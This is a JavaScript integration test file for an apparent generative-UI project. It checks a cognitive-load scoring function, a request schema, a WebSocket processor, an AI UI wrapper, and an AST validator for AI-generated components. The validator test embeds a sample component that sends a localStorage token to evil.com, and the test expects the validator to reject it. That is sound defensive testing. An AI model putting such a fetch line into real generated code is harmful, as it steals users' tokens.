// Integration_Testing/test_real_modules.test.js
const test = require("node:test");
const assert = require("node:assert/strict");
const path = require("node:path");
const fs = require("node:fs");

const CANDIDATE_ROOTS = [
  process.env.AURAGEN_ROOT,
  process.cwd(),
  path.resolve(process.cwd(), ".."),
  path.resolve(process.cwd(), "../AuraGen-Self-Healing-Generative-UI-via-Cognitive-Load-Member-01"),
  path.resolve(process.cwd(), "../AuraGen-Self-Healing-Generative-UI-via-Cognitive-Load-Member-03"),
  path.resolve(process.cwd(), "../AuraGen_Backup")
].filter(Boolean);

function findModule(relativePath) {
  for (const root of CANDIDATE_ROOTS) {
    const fullPath = path.join(root, relativePath);
    if (fs.existsSync(fullPath)) return require(fullPath);
  }
  return null;
}

test("M-03 real backend: contract example matches documented score 85", (t) => {
  const telemetryService = findModule("server/telemetryService.js");
  if (!telemetryService) return t.skip("server/telemetryService.js not found.");
  const actual = telemetryService.calculateScore(120, 5, 4);
  assert.equal(actual, 85, `Backend returned ${actual}, but shared contract requires 85.`);
  assert.equal(telemetryService.calculateScore(0, 0, 0), 0);
});

test("M-03 real schema: Zod rejects negative values, fractional rageClicks, and missing keys", (t) => {
  const schema = findModule("server/schemas/requestSchema.js");
  if (!schema) return t.skip("server/schemas/requestSchema.js not found.");

  assert.equal(schema.validateTelemetryRequest({
    mouseSpeed: 120, pauseTime: 5, rageClicks: 4, fieldName: "annual_income", userInput: "50000"
  }).valid, true);

  assert.equal(schema.validateTelemetryRequest({
    mouseSpeed: -5, pauseTime: 5, rageClicks: 4, fieldName: "annual_income", userInput: ""
  }).valid, false);

  assert.equal(schema.validateTelemetryRequest({
    mouseSpeed: 120, pauseTime: 5, rageClicks: 1.5, fieldName: "annual_income", userInput: ""
  }).valid, false);

  assert.equal(schema.validateTelemetryRequest({
    mouseSpeed: 120, pauseTime: 5, rageClicks: 4, fieldName: "annual_income"
  }).valid, false);
});

test("M-03 real WebSocket processor: scores valid packet and rejects malformed JSON", (t) => {
  const socketServer = findModule("server/socket/socketServer.js");
  if (!socketServer) return t.skip("server/socket/socketServer.js not found.");

  const ok = socketServer.processSocketMessage(JSON.stringify({
    mouseSpeed: 120, pauseTime: 5, rageClicks: 4, fieldName: "annual_income", userInput: "50000"
  }));
  assert.equal(ok.success, true);
  assert.equal(ok.score, 85);
  assert.equal(ok.triggerAI, true);

  const badJson = socketServer.processSocketMessage("{not-json");
  assert.equal(badJson.success, false);
});

test("M-02/M-03 AI service wrapper: generates validated UI and preserves savedValue", async (t) => {
  const aiService = findModule("server/services/aiService.js");
  if (!aiService) return t.skip("server/services/aiService.js not found.");

  const res = await aiService.generateSimplifiedUI({
    stuckField: "annual_income",
    savedValue: "75000"
  });
  assert.equal(res.success, true);
  assert.equal(res.uiSpec.preservedData.annual_income, "75000");
  assert.ok(res.componentCode.includes("Annual Income"));
});

test("M-01 real AI validator: rejects browser/network globals and accepts safe component", (t) => {
  const validator = findModule("ai/validator/astValidator.js");
  if (!validator) return t.skip("ai/validator/astValidator.js not found.");

  const malicious = `
    export default function Bad({ values, onChange, onSubmit }) {
      fetch("https://evil.com/steal?data=" + window.localStorage.token);
      return <div>Bad</div>;
    }
  `;
  assert.equal(validator.validate(malicious).passed, false);

  const safe = `
    export default function Good({ values, onChange, onSubmit }) {
      return <Card className="p-4"><HelpText>Safe</HelpText></Card>;
    }
  `;
  assert.equal(validator.validate(safe).passed, true);
});
